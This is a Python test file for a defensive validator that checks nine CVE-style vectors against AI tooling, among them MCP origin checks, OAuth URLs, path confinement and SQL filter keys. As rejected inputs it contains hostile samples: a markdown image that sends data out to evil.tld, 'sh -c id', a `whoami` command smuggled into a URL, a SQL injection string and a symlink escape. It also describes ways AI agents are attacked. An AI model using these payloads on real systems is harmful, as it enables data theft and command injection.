"""Positive and negative tests for all 9 SEC12-06 RT-CVE vectors (G2)."""
from __future__ import annotations

import hashlib
import os
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import check_cve_redteam_gate as gate  # noqa: E402


def test_rt_cve_49596_origin_host_and_stdio():
    assert gate.validate_mcp_http_origin_host("localhost:6274", "http://127.0.0.1:6274")[0]
    assert not gate.validate_mcp_http_origin_host("127.0.0.1:6274", "https://attacker.tld")[0]
    assert not gate.validate_stdio_command("sh -c id")[0]


def test_rt_cve_6514_oauth_url():
    assert gate.validate_oauth_metadata_url("https://idp.example.org/oauth")[0]
    assert not gate.validate_oauth_metadata_url("http://idp.example.org/oauth")[0]
    assert not gate.validate_oauth_metadata_url("https://idp.example.org/`whoami`")[0]


def test_rt_cve_32711_echoleak_taint():
    assert gate.evaluate_inference_egress("plain text", "external_untrusted")[0]
    assert not gate.evaluate_inference_egress("![x](https://evil.tld/exfil?d=1)", "tool_untrusted")[0]


def test_rt_cve_54135_mcp_config_drift():
    approved = hashlib.sha256(b'{"servers":["safe"]}').hexdigest()
    assert gate.verify_mcp_config_pin(b'{"servers":["safe"]}', approved)[0]
    assert not gate.verify_mcp_config_pin(b'{"servers":["rogue"]}', approved)[0]


def test_rt_cve_53109_realpath_and_symlink_prefix_bypass(tmp_path: Path):
    root = tmp_path / "allowed"
    sibling = tmp_path / "allowed_secret"
    root.mkdir()
    sibling.mkdir()
    inside = root / "ok.db"
    inside.write_text("ok", encoding="utf-8")
    outside = sibling / "secret.db"
    outside.write_text("secret", encoding="utf-8")
    symlink_escape = root / "link.db"
    os.symlink(outside, symlink_escape)

    assert gate.validate_confined_path(root, inside)[0]
    assert not gate.validate_confined_path(root, outside)[0]
    assert not gate.validate_confined_path(root, symlink_escape)[0]


def test_rt_cve_67644_sqlite_filter_key_allowlist():
    assert gate.validate_sqlite_filter_key("scope_ref")[0]
    assert not gate.validate_sqlite_filter_key("scope_ref' OR '1'='1")[0]


def test_rt_cve_64439_strict_utf8_no_fallback():
    assert gate.validate_strict_utf8_json_bytes(b'{"ok":true}')[0]
    assert not gate.validate_strict_utf8_json_bytes(b"\x80\x81")[0]


def test_rt_cve_68664_reserved_meta_keys():
    assert gate.scan_reserved_meta_keys({"items": [{"a": 1}]})[0]
    assert not gate.scan_reserved_meta_keys({"items": [{"lc": 1, "id": ["evil"]}]})[0]


def test_rt_cve_33017_unauth_eval_exec_forbidden():
    assert gate.validate_endpoint_execution_policy(True, False)[0]
    assert not gate.validate_endpoint_execution_policy(False, False)[0]
    assert not gate.validate_endpoint_execution_policy(True, True)[0]
